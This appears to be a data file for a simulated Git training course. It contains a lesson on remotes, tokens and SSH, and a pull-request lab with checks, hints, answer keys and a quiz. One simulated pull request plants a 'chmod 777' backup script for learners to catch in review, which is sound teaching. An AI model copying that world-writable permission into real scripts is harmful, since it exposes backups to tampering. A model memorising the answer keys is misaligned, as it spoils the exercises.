<h2 id="s-names-on-the-well-known-sites">Names on the well-known sites</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Here: Boatyard</th>
<th>GitHub</th>
<th>GitLab</th>
<th>Bitbucket</th>
</tr>
</thead>
<tbody><tr>
<td>repository</td>
<td>repository</td>
<td>project</td>
<td>repository</td>
</tr>
<tr>
<td>organisation</td>
<td>organization</td>
<td>group</td>
<td>workspace</td>
</tr>
<tr>
<td>pull request</td>
<td>pull request</td>
<td>merge request</td>
<td>pull request</td>
</tr>
<tr>
<td>Actions, workflows</td>
<td>Actions, workflows</td>
<td>CI/CD pipelines</td>
<td>Pipelines</td>
</tr>
<tr>
<td>personal access token</td>
<td>personal access token</td>
<td>personal access token</td>
<td>API token</td>
</tr>
</tbody></table></div>
<p>The Git commands are the same everywhere. Only the address changes.</p>
<h2 id="s-clone">Clone</h2>
<pre><code class="language-bash">git clone https://boatyard.example/harbourline/berth-board.git
</code></pre>
<p>This makes a folder <code>berth-board</code> with the full history, checks out the main branch, and remembers the address under the name <strong>origin</strong>.</p>
<pre><code class="language-bash">git remote -v                       # which addresses?
git remote add backup /srv/git/x    # a second one
git remote set-url origin NEW       # change it
</code></pre>
<p>There are two kinds of address:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>Looks like</th>
<th>Proves who you are with</th>
</tr>
</thead>
<tbody><tr>
<td>HTTPS</td>
<td><code>https://boatyard.example/owner/name.git</code></td>
<td>a token</td>
</tr>
<tr>
<td>SSH</td>
<td><code>git@boatyard.example:owner/name.git</code></td>
<td>a key pair</td>
</tr>
</tbody></table></div>
<p>A <strong>public</strong> repository can be cloned by everybody. For a private one, and for every push, the site wants to know who you are.</p>
<h2 id="s-tokens">Tokens</h2>
<p>The big hosting sites, GitHub first in 2021, do not accept your password for Git any more. In its place you make a <strong>personal access token</strong>: a long random text for a program. It is better than a password for three reasons:</p>
<ul>
<li>you choose <strong>which repositories</strong> it opens,</li>
<li>you choose <strong>what it may do</strong> there,</li>
<li>it can <strong>expire</strong>, and you can revoke it alone.</li>
</ul>
<p>Take the smallest token that does the job. In 2022, stolen tokens of two companies were used to copy private repositories of dozens of organisations. A small token makes a small accident.</p>
<p>When Git asks <code>Username</code>, type your login. When it asks <code>Password</code>, paste the token. You see nothing while you paste.</p>
<p>Typing it every time is annoying, so a <strong>credential helper</strong> can remember it:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Where the token goes</th>
</tr>
</thead>
<tbody><tr>
<td><code>git config --global credential.helper cache</code></td>
<td>into memory, for 15 minutes</td>
</tr>
<tr>
<td><code>git config --global credential.helper store</code></td>
<td>into <code>~/.git-credentials</code>, as <strong>plain text</strong></td>
</tr>
<tr>
<td><code>manager</code>, <code>osxkeychain</code>, <code>libsecret</code></td>
<td>into the password store of the system. The best choice on a real computer</td>
</tr>
</tbody></table></div>
<p>Never put a token into the address (<code>https://name:token@...</code>). It would stand in <code>.git/config</code>, in your shell history, and in logs.</p>
<h2 id="s-push">Push</h2>
<pre><code class="language-bash">git push
</code></pre>
<p>This uploads the commits of your branch. Git prints which branch has moved on the server:</p>
<pre><code>To https://boatyard.example/harbourline/berth-board.git
   4f1c2ab..91d0e7c  main -&gt; main
</code></pre>
<p>For a new branch, tell Git once where it belongs. From then on, <code>git push</code> and <code>git pull</code> are enough:</p>
<pre><code class="language-bash">git push -u origin notes/tides
</code></pre>
<p>The partner of a branch on the server is its <strong>upstream</strong>. <code>git branch -vv</code> lists them. <code>git status</code> compares: <em>Your branch is ahead of &#39;origin/main&#39; by 1 commit.</em></p>
<h2 id="s-fetch-and-pull">Fetch and pull</h2>
<p><code>origin/main</code> is a <strong>remote-tracking branch</strong>: a note in your copy that says where <code>main</code> was on the server when you last talked to it. It is not live.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Downloads</th>
<th>Changes your branch</th>
</tr>
</thead>
<tbody><tr>
<td><code>git fetch</code></td>
<td>yes</td>
<td>no</td>
</tr>
<tr>
<td><code>git pull</code></td>
<td>yes</td>
<td>yes, by merge or rebase</td>
</tr>
</tbody></table></div>
<p>A careful habit:</p>
<pre><code class="language-bash">git fetch
git log --oneline main..origin/main     # what is new there?
git diff main origin/main               # and what does it change?
git pull
</code></pre>
<h2 id="s-rejected">Rejected</h2>
<pre><code> ! [rejected]        main -&gt; main (fetch first)
error: failed to push some refs to &#39;https://boatyard.example/...&#39;
hint: Updates were rejected because the remote contains work that you do not
hint: have locally.
</code></pre>
<p>Somebody pushed before you. Git protects their commits. First bring them in. There are two ways:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Result</th>
</tr>
</thead>
<tbody><tr>
<td><code>git pull --no-rebase</code></td>
<td>a merge commit joins both lines</td>
</tr>
<tr>
<td><code>git pull --rebase</code></td>
<td>your commits are placed on top of theirs. One straight line</td>
</tr>
</tbody></table></div>
<p>If both sides have new commits and you have chosen neither, <code>git pull</code> stops and asks you to decide. You can do it once and for all: <code>git config --global pull.rebase true</code>.</p>
<p><strong>Do not use</strong> <code>git push --force</code> to get rid of the message. It deletes the work of the others. Lab 8 shows the one case where a careful form of it is right.</p>
<h2 id="s-tidy-up">Tidy up</h2>
<pre><code class="language-bash">git fetch --prune                        # forget branches that are gone on the server
git push origin --delete notes/tides     # delete a branch on the server
git remote show origin                   # everything about the remote
</code></pre>
<h2 id="s-ssh">SSH</h2>
<p>A key pair has a private half that stays on your computer, and a public half that you give away.</p>
<ol>
<li><code>ssh-keygen -t ed25519</code> makes the pair.</li>
<li>On the site: Settings, <strong>SSH and signing keys</strong>. Add the content of the file that ends in <strong><code>.pub</code></strong>.</li>
<li><code>git remote set-url origin git@boatyard.example:harbourline/berth-board.git</code></li>
</ol>
<p>At the first contact, SSH shows the <strong>fingerprint</strong> of the server and asks whether you trust it. Compare it with the one that the site publishes in its help pages. After that, your computer remembers it. <code>ssh -T git@boatyard.example</code> tests the key.</p>
<p>The user name in the address is always <code>git</code>. The site recognises you by your key.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>Boatyard is a window on the desktop. The address bar works, but there is no other website. Next to each command on its pages is a small button that types it into the terminal. Clicking your picture opens the menu with your settings, as on the real sites.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Basics-Working-with-Remotes" target="_blank" rel="noopener noreferrer">Pro Git: Working with Remotes</a></li>
<li><a href="https://git-scm.com/docs/git-push" target="_blank" rel="noopener noreferrer">The manual of git push</a></li>
<li><a href="https://git-scm.com/docs/gitcredentials" target="_blank" rel="noopener noreferrer">The manual of gitcredentials</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"07-pull-requests",title:"Pull requests and reviews",summary:"Propose a change, read what the automatic check says, answer a review, merge, and find the dangerous line in the work of a colleague.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","pull request","code review","fork"],objectives:["Open a pull request that is easy to review","Read a failed check","Answer and give a review","Choose how to merge","Contribute to a project without write access"],standards:{nist:["SP 800-218"],owasp:["CICD-SEC-1"],cwe:["CWE-732"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","boatyard","gitgraph","editor","files","guide"],open:["terminal","boatyard"],banner:!1,notify:{title:"From: Mary Oakley",body:"Nobody pushes to main directly any more. Please repair issue 3 with a pull request. Paige will review it. And Martin waits for somebody to look at his.",icon:"boatyard"},git:{ssh:!0,tab:"hist",hub:{at:"/harbourline/berth-board/issues/3",repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",rules:[{pattern:"main",pr:!0,approvals:1,checks:["test"],admins:!0}],steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,free,
4,Cormorant,2026-11-17
4,free,
5,Petrel,2026-09-20
6,Gannet,2026-10-19
`,"board.conf":`title="Berth board"
lines=7
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.

Changes come in through pull requests. \`./test.sh\` must pass.
`,"test.sh":{mode:"100755",data:`#!/usr/bin/env bash
# Checks the berth list before it goes to the display
set -euo pipefail
cd "$(dirname "$0")"
. ./board.conf
n=$(grep -c '^[0-9]' berths.csv)
if [ "$n" != "$lines" ]; then
  echo "FAIL: berths.csv has $n lines, but board.conf says lines=$lines"
  exit 1
fi
dup=""
# TODO check for berths that are listed twice
if [ -n "$dup" ]; then echo "FAIL: listed twice: $dup"; exit 1; fi
echo "ok: $n lines"
`}}},{c:"Run the test for every pull request",by:"paige",days:30,f:{".boatyard/workflows/test.yml":`name: Board test
on:
  push:
    branches: [main]
  pull_request:
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Check the berth list
        run: ./test.sh
`}},{b:"martin/backup",by:"martin"},{c:"Back up the berth list every night",by:"martin",days:1.4,f:{"backup.sh":{mode:"100755",data:`#!/usr/bin/env bash
# Copies the berth list to the backup folder. Runs every night from cron
set -euo pipefail
target=/srv/backups/berths
mkdir -p "$target"
chmod 777 "$target"
cp berths.csv "$target/berths-$(date +%F).csv"
find "$target" -name 'berths-*.csv' -mtime +30 -delete
echo "backup done"
`}},a:{"README.md":"\nA backup runs every night, see `backup.sh`.\n"}},{sw:"main",by:"mary"}],issues:[{title:"Show the time in the hall",by:"lily",days:20,state:"closed"},{title:"Use bigger letters",by:"martin",days:15,labels:["enhancement"]},{title:"Berth 4 is shown twice",by:"lily",days:2,labels:["bug"],body:"On the display in the hall, berth 4 is there **two times**: once with Cormorant, once free.\n\nExpected: one line for each berth. Cormorant is right, she arrived yesterday.\n\nTo repeat it: run `./show.sh`, or look into `berths.csv`."},{title:"Write down who has the key of the office",by:"mary",days:1.8}],pulls:[{title:"Back up the berth list every night",by:"martin",head:"martin/backup",days:1.3,body:"Copies the list to `/srv/backups` every night and keeps 30 days.\n\nTested on files01 for two days.",request:["learner"]}]},{name:"tidelines/harbour-clock",desc:"A small open source clock for harbours",visibility:"public",collab:{},steps:[{c:"First version",by:"Dana Whitlock <dana@whitlock.example>",days:400,f:{"README.md":`# Harbour clock

Shows the time and the tide of every harbor.
`,"clock.sh":`#!/usr/bin/env bash
date '+%H:%M'
`,"CONTRIBUTING.md":`Small pull requests are welcome. British spelling, please.
`}}]}],react:[{on:["checks","ready"],branch:"/^(?!martin)/",repo:"harbourline/berth-board",green:!0,lacks:["test.sh","/uniq -d/"],by:"paige",state:"changes",body:"Good catch, and thank you for the clear description. One thing before we merge: nothing stops this from happening again. The test has a TODO for exactly that. Can you take my suggestion?",line:["test.sh","/TODO check for berths/","This finds every berth that is in the list more than once:\n\n```suggestion\ndup=$(cut -d, -f1 berths.csv | sort | uniq -d)\n```"]},{on:["push","ready","checks"],branch:"/^(?!martin)/",repo:"harbourline/berth-board",has:["test.sh","/uniq -d/"],by:"paige",state:"approve",body:"Perfect. Now the test guards the list."},{on:"open",repo:"tidelines/harbour-clock",by:"dana",body:"Thank you! Small things like this make a project better. I will merge it tonight."}],users:{dana:{name:"Dana Whitlock",email:"dana@whitlock.example",org:null}}},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git"}]}},checks:[{id:"read",title:"Read issue 3 on Boatyard. Which ship really lies at berth 4?",type:"answer_submitted",prompt:"Ship",accept:["Cormorant"],see:{t:"The way of a change",id:"s-the-way-of-a-change"},near:[{k:"ans",v:"free",html:"That is the wrong line. Which ship arrived yesterday?"}],hints:["The browser is open at issue 3 already.","Read what Lily expects, below the bold words.","She writes that <strong>Cormorant</strong> is right."],learnHtml:"An issue is a note about a problem, with a number and a place for questions. Read it to the end before you start. Often the answer to what should happen is already there.",answer:{v:"Cormorant"},titleHtml:"Read issue 3 on Boatyard. Which ship really lies at berth 4?"},{id:"branch",title:"In `~/berth-board`, make a branch `fix/berth-4`, remove the wrong line, commit, and push the branch",type:"simulated_state",condition:"branch(hub:harbourline/berth-board, fix/berth-4) && fileLike(hub:harbourline/berth-board, fix/berth-4, berths.csv, /^4,Cormorant/m) && !fileLike(hub:harbourline/berth-board, fix/berth-4, berths.csv, /^4,free/m)",see:{t:"The way of a change",id:"s-the-way-of-a-change"},near:[{k:"if",cond:"git-push-rejected ~ /protected/",html:"<code>main</code> is protected, nobody may push there directly. Make a branch from your commit: <code>git switch -c fix/berth-4</code>, then <code>git push -u origin fix/berth-4</code>."},{k:"if",cond:"onbranch(/home/learner/berth-board, fix/berth-4) && fileLike(/home/learner/berth-board, HEAD, berths.csv, /^4,free/m)",html:"You are on the branch. Remove the line <code>4,free,</code> from <code>berths.csv</code>, and commit."},{k:"if",cond:"onbranch(/home/learner/berth-board, fix/berth-4)",html:"Committed? Then push it: <code>git push -u origin fix/berth-4</code>."}],hints:["<code>git switch -c fix/berth-4</code>, then remove the line <code>4,free,</code> from <code>berths.csv</code>.","Commit, then push the new branch with <code>-u</code>.","<code>git switch -c fix/berth-4</code>, <code>sed -i &#39;/^4,free,/d&#39; berths.csv</code>, <code>git commit -am &quot;Remove the second line for berth 4&quot;</code>, <code>git push -u origin fix/berth-4</code>."],learnHtml:"Your change gets its own branch, so <code>main</code> stays as it is until somebody else has looked at it. A slash in the name is only decoration, it groups the branches.",answer:{cmds:["git switch -c fix/berth-4","sed -i '/^4,free,/d' berths.csv",'git commit -am "Remove the second line for berth 4"',"git push -u origin fix/berth-4"]},titleHtml:"In <code>~/berth-board</code>, make a branch <code>fix/berth-4</code>, remove the wrong line, commit, and push the branch"},{id:"open",title:"Open a pull request for it. Say in the description that it fixes issue 3, so that the issue closes by itself",detail:"The words `Fixes #3` do that.",type:"simulated_state",condition:"pullLike(harbourline/berth-board, mine, body, /(fix(es|ed)?|close[sd]?|resolve[sd]?):? #3\\b/i) && pullLike(harbourline/berth-board, mine, base, /^main$/)",see:{t:"Open a pull request",id:"s-open-a-pull-request"},near:[{k:"if",cond:"pull(harbourline/berth-board, mine, open)",html:"The pull request is open, but it does not mention the issue. Click Edit in its first box, and add <code>Fixes #3</code>."}],hints:["Follow the address, or open the repository on Boatyard: Pull requests, New pull request, and choose your branch.","Write in the description why the line is wrong, and <code>Fixes #3</code>.","Open <code>boatyard.example/harbourline/berth-board/pull/new/fix/berth-4</code>. Write <code>Fixes #3</code> into the description. Click Create pull request."],learnHtml:"The push has printed an address that leads directly to the form. The description is for the reviewer: what, why, how tested. With the words Fixes #3, the site connects the two and closes the issue when the change is merged.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/pull/new/fix/berth-4</code>.","Write <code>Fixes #3</code> into the description.","Click Create pull request."]},titleHtml:"Open a pull request for it. Say in the description that it fixes issue 3, so that the issue closes by itself",detailHtml:"The words <code>Fixes #3</code> do that."},{id:"red",title:"The automatic check has failed. Read its log. Which file has the wrong number of lines in it?",type:"answer_submitted",prompt:"File name",accept:["board.conf"],see:{t:"When a check fails",id:"s-when-a-check-fails"},near:[{k:"ans",v:"berths.csv",html:"The list is right now. Which other file still says 7?"},{k:"ans",v:"test.sh",html:"That is the test itself. It compares two files. Which one says 7?"}],hints:["In your pull request, click Details next to the red cross, or the tab Checks.","The failed step is open. Read the line that starts with FAIL.","It says: berths.csv has 6 lines, but <strong>board.conf</strong> says lines=7."],learnHtml:"The check runs the same test as <code>./test.sh</code> on your computer, but nobody can forget it. A red cross is not a shame. It is cheap to repair now, and expensive later.",answer:{v:"board.conf"},titleHtml:"The automatic check has failed. Read its log. Which file has the wrong number of lines in it?"},{id:"green",title:"Repair that on the same branch, and push. The check must become green",type:"simulated_state",condition:"pull(harbourline/berth-board, mine, green)",see:{t:"When a check fails",id:"s-when-a-check-fails"},near:[{k:"if",cond:"fileLike(/home/learner/berth-board, fix/berth-4, board.conf, /lines=6/)",html:"Repaired at home. Now <code>git push</code>."},{k:"if",cond:"pull(harbourline/berth-board, mine, closed)",html:"The pull request is closed. Reopen it, at the bottom of the page."}],hints:["In <code>board.conf</code>, the number of lines must be 6.","<code>sed -i &#39;s/lines=7/lines=6/&#39; board.conf</code>, then run <code>./test.sh</code> before you push.","<code>sed -i &#39;s/lines=7/lines=6/&#39; board.conf</code>, <code>git commit -am &quot;Set the number of lines to 6&quot;</code>, <code>git push</code>."],learnHtml:"You repair it on the same branch. The pull request notices the new commit by itself, and the check starts again. The reviewer sees both commits.",answer:{cmds:["sed -i 's/lines=7/lines=6/' board.conf","./test.sh",'git commit -am "Set the number of lines to 6"',"git push"]},titleHtml:"Repair that on the same branch, and push. The check must become green"},{id:"answer",title:"Paige asks for a change. Read her comment on the line, and take her suggestion into your branch",detail:"Conversation, in your pull request.",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, fix/berth-4, test.sh, /uniq -d/) || fileLike(hub:harbourline/berth-board, main, test.sh, /uniq -d/)",see:{t:"The review",id:"s-the-review"},near:[{k:"if",cond:"pull(harbourline/berth-board, mine, settled) && hub-resolved",html:"Resolving hides the comment, but the change is not made. Click Unresolve conversation, then Commit suggestion."},{k:"if",cond:"pull(harbourline/berth-board, mine, red)",html:"The check is red again. Read its log first."}],hints:["Open your pull request on Boatyard. The comment of Paige stands in the conversation, below the code line.","Below her suggestion is the button Commit suggestion. Or change the line in <code>test.sh</code> yourself, commit and push.","Open <code>boatyard.example/harbourline/berth-board/pull/6</code>. Scroll to the comment of Paige. Click Commit suggestion."],learnHtml:"A good reviewer does not only look at what you changed, but also at what is missing: a test, so that the mistake cannot come back. Her comment contains the finished line. You can take it with one click.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/pull/6</code>.","Scroll to the comment of Paige.","Click Commit suggestion."]},titleHtml:"Paige asks for a change. Read her comment on the line, and take her suggestion into your branch",detailHtml:"Conversation, in your pull request."},{id:"merge",title:"She approves. Merge with one single commit (squash), and delete the branch on the server",type:"simulated_state",condition:"pull(harbourline/berth-board, mine, merged, squash, nobranch) && issue(harbourline/berth-board, 3, closed)",see:{t:"Three ways to merge",id:"s-three-ways-to-merge"},near:[{k:"if",cond:"pull(harbourline/berth-board, mine, merged, squash)",html:"Merged. Now click Delete branch in the same box."},{k:"if",cond:"pull(harbourline/berth-board, mine, merged) && !pull(harbourline/berth-board, mine, squash)",html:"It is merged, but not as one commit. For the practice, use Reset at the top of the lab, or remember it for the next time."},{k:"if",cond:"!pull(harbourline/berth-board, mine, approved)",html:"Paige has not approved yet. If the check is green and her suggestion is in, ask her again with the round arrow next to her name."}],hints:["At the end of the conversation is the merge box. Next to the green button is a menu for the method.","Choose Squash and merge in the menu Method, then click the green button. After that, a button Delete branch appears.","Wait until Paige has approved. Open the menu Method and choose Squash and merge. Click Squash and merge. Click Delete branch."],learnHtml:"Your branch has three small commits for one topic. Squash makes one good commit out of them. The rule for <code>main</code> has waited for two things: a green check and one approval.",answer:{steps:["Wait until Paige has approved.","Open the menu Method and choose Squash and merge.","Click Squash and merge.","Click Delete branch."]},titleHtml:"She approves. Merge with one single commit (squash), and delete the branch on the server"},{id:"home",title:"Clean up at home: go to `main`, get the news, and delete your old branch",type:"simulated_state",condition:"onbranch(/home/learner/berth-board, main) && nobranch(/home/learner/berth-board, fix/berth-4) && fileLike(/home/learner/berth-board, main, test.sh, /uniq -d/)",see:{t:"Three ways to merge",id:"s-three-ways-to-merge"},near:[{k:"if",cond:"git-not-merged",html:"Git cannot see that the content is in <code>main</code>, because of the squash. You know better: <code>git branch -D fix/berth-4</code>."},{k:"if",cond:"onbranch(/home/learner/berth-board, main) && !fileLike(/home/learner/berth-board, main, test.sh, /uniq -d/)",html:"You are on <code>main</code>. Now <code>git pull</code>."}],hints:["<code>git switch main</code>, then get the news from the server.","<code>git pull</code>, then delete the branch. The small <code>-d</code> will refuse. Read why.","<code>git switch main</code>, <code>git pull</code>, <code>git branch -D fix/berth-4</code>."],learnHtml:"The server is clean, but your computer still has the old branch. Git does not know that it was merged, because the squash made a different commit. That is why the small <code>-d</code> refuses.",answer:{cmds:["git switch main","git pull","git branch -D fix/berth-4"]},titleHtml:"Clean up at home: go to <code>main</code>, get the news, and delete your old branch"},{id:"local",title:"Now the pull request of Martin, number 5. Get it onto your computer as a branch `pr-5`, so that you can try it",detail:"The server keeps every pull request under `refs/pull/NUMBER/head`.",type:"simulated_state",condition:"branch(/home/learner/berth-board, pr-5) && intree(/home/learner/berth-board, pr-5, backup.sh)",see:{t:"The review",id:"s-the-review"},near:[{k:"if",cond:"git-fetch && !branch(/home/learner/berth-board, pr-5)",html:"The commits are here, but without a name. Put a colon and <code>pr-5</code> at the end: <code>git fetch origin pull/5/head:pr-5</code>."}],hints:["The command is <code>git fetch origin</code>, followed by what you want, a colon, and the name of the new branch.","What you want is <code>pull/5/head</code>. The new branch is <code>pr-5</code>.","<code>git fetch origin pull/5/head:pr-5</code>"],learnHtml:"Reading is good, trying is better. The server keeps the newest commit of every pull request under a special name, which a normal fetch does not bring. You ask for it and choose the name of the branch yourself.",answer:{cmds:["git fetch origin pull/5/head:pr-5"]},titleHtml:"Now the pull request of Martin, number 5. Get it onto your computer as a branch <code>pr-5</code>, so that you can try it",detailHtml:"The server keeps every pull request under <code>refs/pull/NUMBER/head</code>."},{id:"review",title:"One line in his `backup.sh` lets everybody on the server change the backups. Comment on this line, and request changes",type:"simulated_state",condition:"pull(harbourline/berth-board, 5, review:changes, line:backup.sh)",see:{t:"What to look for",id:"s-what-to-look-for"},near:[{k:"if",cond:"pull(harbourline/berth-board, 5, line:backup.sh)",html:"Your comment is there. Now open Review changes, choose Request changes, and submit."},{k:"if",cond:"pull(harbourline/berth-board, 5, review:approve)",html:"You approved it! Look again at the line with <code>chmod</code>. You can still submit another review with Request changes."},{k:"if",cond:"pull(harbourline/berth-board, 5, review:changes)",html:"Good decision. Say it at the line itself too: click its blue number and add a comment."}],hints:["Look at <code>git diff main...pr-5</code>, or at the tab Files changed of pull request 5. What do the three digits after <code>chmod</code> allow?","On Files changed, click the blue number of the line with <code>chmod 777</code>. Write why it is dangerous, and Start a review.","Open <code>boatyard.example/harbourline/berth-board/pull/5/files</code>. Click the blue line number of the line <code>chmod 777</code>. Write a comment, for example that 700 is enough, and click Start a review. Open Review changes, choose Request changes, and click Submit review."],learnHtml:"The pull request looks harmless and was tested. But after this script has run, every account on the server can change or delete the backups. Somebody who breaks in would thank Martin. Say what is wrong, and what would be better.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/pull/5/files</code>.","Click the blue line number of the line <code>chmod 777</code>.","Write a comment, for example that 700 is enough, and click Start a review.","Open Review changes, choose Request changes, and click Submit review."]},titleHtml:"One line in his <code>backup.sh</code> lets everybody on the server change the backups. Comment on this line, and request changes"},{id:"fork",title:"The project `tidelines/harbour-clock` belongs to strangers. You may read it, but not push. Make your own copy of it on Boatyard",type:"simulated_state",condition:"repo(hub:learner/harbour-clock)",see:{t:"Forks",id:"s-forks"},near:[{k:"cmd",re:"^git (clone|remote)",fl:"",html:"A clone is a copy on your computer. A fork is a copy on the site. Use the button Fork on the page of the project."}],hints:["Open <code>boatyard.example/tidelines/harbour-clock</code>. At the top right is a button.","Click Fork, then Create fork.","Open <code>boatyard.example/tidelines/harbour-clock/fork</code>. Click Create fork."],learnHtml:"This is how open source works. Nobody has to trust you with their repository. You work in your own copy, and they decide what they take.",answer:{steps:["Open <code>boatyard.example/tidelines/harbour-clock/fork</code>.","Click Create fork."]},titleHtml:"The project <code>tidelines/harbour-clock</code> belongs to strangers. You may read it, but not push. Make your own copy of it on Boatyard"},{id:"give",title:"Its readme says harbor, but the project wants British spelling. Repair the word in your copy, on the website, and offer it to them as a pull request",type:"simulated_state",condition:"pull(tidelines/harbour-clock, mine, fork) && !fileLike(hub:tidelines/harbour-clock, refs/pull/1/head, README.md, /harbor\\b/)",see:{t:"Forks",id:"s-forks"},near:[{k:"if",cond:"repo(hub:learner/harbour-clock) && fileLike(hub:learner/harbour-clock, main, README.md, /of every harbour\\b/)",html:"The word is repaired in your copy. Now offer it: on the page of your fork, click Contribute."},{k:"if",cond:"hub-webcommit && !pull(tidelines/harbour-clock, mine, fork)",html:"The change is in your fork. The original does not know about it yet. Open a pull request, with <code>tidelines/harbour-clock</code> as the base."}],hints:["In your fork, open <code>README.md</code> and click Edit.","Change harbor to harbour. Below, choose Create a new branch for this commit. Then Commit changes, and Create pull request.","Open <code>boatyard.example/learner/harbour-clock/edit/main/README.md</code>. Change harbor to harbour. Choose Create a new branch for this commit and start a pull request. Click Commit changes. Click Create pull request."],learnHtml:"For one word, the website is enough. It makes a branch in your fork, commits there, and leads you to the form. The base is the original project, the compare branch is yours.",answer:{steps:["Open <code>boatyard.example/learner/harbour-clock/edit/main/README.md</code>.","Change harbor to harbour.","Choose Create a new branch for this commit and start a pull request.","Click Commit changes.","Click Create pull request."]},titleHtml:"Its readme says harbor, but the project wants British spelling. Repair the word in your copy, on the website, and offer it to them as a pull request"}],flags:[],quiz:[{id:"q1",prompt:"What is a pull request?",options:["A copy of a repository in your account","A proposal to merge one branch into another","A request for read access to a repository","A Git command that downloads a branch and merges it"],correct:1,explanation:"Git itself knows only branches and merges. The pull request is an invention of the hosting sites. GitLab calls it a merge request.",promptHtml:"What is a pull request?",optionsHtml:["A copy of a repository in your account","A proposal to merge one branch into another","A request for read access to a repository","A Git command that downloads a branch and merges it"],explHtml:"Git itself knows only branches and merges. The pull request is an invention of the hosting sites. GitLab calls it a merge request."},{id:"q2",prompt:"The reviewer asks for a change. How do you deliver it?",options:["Commit to the same branch and push","Send the file to the reviewer by email","Edit the file on `main`","Close it, and open a new pull request with all changes"],correct:0,explanation:"The pull request follows the branch. New commits appear in it by themselves, and the checks run again.",promptHtml:"The reviewer asks for a change. How do you deliver it?",optionsHtml:["Commit to the same branch and push","Send the file to the reviewer by email","Edit the file on <code>main</code>","Close it, and open a new pull request with all changes"],explHtml:"The pull request follows the branch. New commits appear in it by themselves, and the checks run again."},{id:"q3",prompt:"Which pull request will get the best review?",options:["One line that says misc","40 lines, one topic, and a reason why","300 lines without a description","2,000 lines, five topics, and a long description"],correct:1,explanation:"People find most mistakes in small changes. In a large one, they get tired and approve.",promptHtml:"Which pull request will get the best review?",optionsHtml:["One line that says misc","40 lines, one topic, and a reason why","300 lines without a description","2,000 lines, five topics, and a long description"],explHtml:"People find most mistakes in small changes. In a large one, they get tired and approve."},{id:"q4",prompt:"When is a fork needed?",options:["When two people work on the same file","For every change, even in your own project","When you may not create branches in the project","When the project is private and you have the role write"],correct:2,explanation:"In your own team you work with branches in one repository. For projects of strangers, you work in your copy and offer the result.",promptHtml:"When is a fork needed?",optionsHtml:["When two people work on the same file","For every change, even in your own project","When you may not create branches in the project","When the project is private and you have the role write"],explHtml:"In your own team you work with branches in one repository. For projects of strangers, you work in your copy and offer the result."},{id:"q5",prompt:"A pull request changes the workflow file and is called fix typo. What do you do as a reviewer?",options:["Merge it later, when there is time","Approve it, because a typo cannot do any damage","Close it without a word","Read the workflow change closely, and ask"],correct:3,explanation:"Workflows run with the rights of the repository. A change there that does not fit the title is one of the classic signs of an attack.",promptHtml:"A pull request changes the workflow file and is called fix typo. What do you do as a reviewer?",optionsHtml:["Merge it later, when there is time","Approve it, because a typo cannot do any damage","Close it without a word","Read the workflow change closely, and ask"],explHtml:"Workflows run with the rights of the repository. A change there that does not fit the title is one of the classic signs of an attack."}],groups:[{title:"Propose a change",checks:["read","branch","open"]},{title:"Checks and reviews",checks:["red","green","answer","merge","home"]},{title:"The other side",checks:["local","review","fork","give"]}],walk:`<ol>
<li>Read the issue.</li>
<li>Make a branch, repair the list, push.</li>
<li>Open the pull request with <code>Fixes #3</code>.</li>
<li>Read the failed check.</li>
<li>Repair and push again.</li>
<li>Take the suggestion of Paige.</li>
<li>Squash, merge, delete the branch.</li>
<li>Clean up at home.</li>
<li>Get pull request 5 as a branch.</li>
<li>Review it and request changes.</li>
<li>Fork <code>tidelines/harbour-clock</code>.</li>
<li>Edit the word and open a pull request to the original.</li>
</ol>
`,lessonHtml:`<p>A <strong>pull request</strong> says: here is a branch with my change, please look at it and merge it. It is the heart of teamwork on hosting sites, and it is a security control: no single person can bring code into production alone.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>From an issue to a merged change</li>
<li>Read an automatic check that failed</li>
<li>Answer a review, and write a good one</li>
<li>Merge commit, squash or rebase</li>
<li>Contribute to projects of other people with a fork</li>
</ul>
<h2 id="s-the-way-of-a-change">The way of a change</h2>
<ol>
<li>An <strong>issue</strong> describes a problem or a wish. It has a number, for example #3.</li>
<li>You make a <strong>branch</strong> and commit your change.</li>
<li>You <strong>push</strong> the branch and open a pull request.</li>
<li><strong>Checks</strong> run by themselves: tests, linters, security scans.</li>
<li>A colleague <strong>reviews</strong>. You answer and improve.</li>
<li>Somebody <strong>merges</strong>. The branch is deleted.</li>
</ol>
<p>On GitLab it is called <strong>merge request</strong>. Everything else is nearly the same.</p>
<h2 id="s-open-a-pull-request">Open a pull request</h2>
<p>After a push, Git prints the address:</p>
<pre><code>remote: Create a pull request for &#39;fix/berth-4&#39; on Boatyard by visiting:
remote:      https://boatyard.example/harbourline/berth-board/pull/new/fix/berth-4
</code></pre>
<p>You choose the <strong>base</strong> (where it should go, usually <code>main</code>) and the <strong>compare</strong> branch (yours). Then you write:</p>
<ul>
<li>a <strong>title</strong> that says what it does,</li>
<li>a <strong>description</strong>: why, how you tested it, what the reviewer should look at first,</li>
<li><code>Fixes #3</code>: when it is merged into the main branch, the issue closes by itself. <em>Closes</em> and <em>Resolves</em> work too.</li>
</ul>
<p>If it is not ready yet, open it as a <strong>draft</strong>. Then people can look, but nobody can merge.</p>
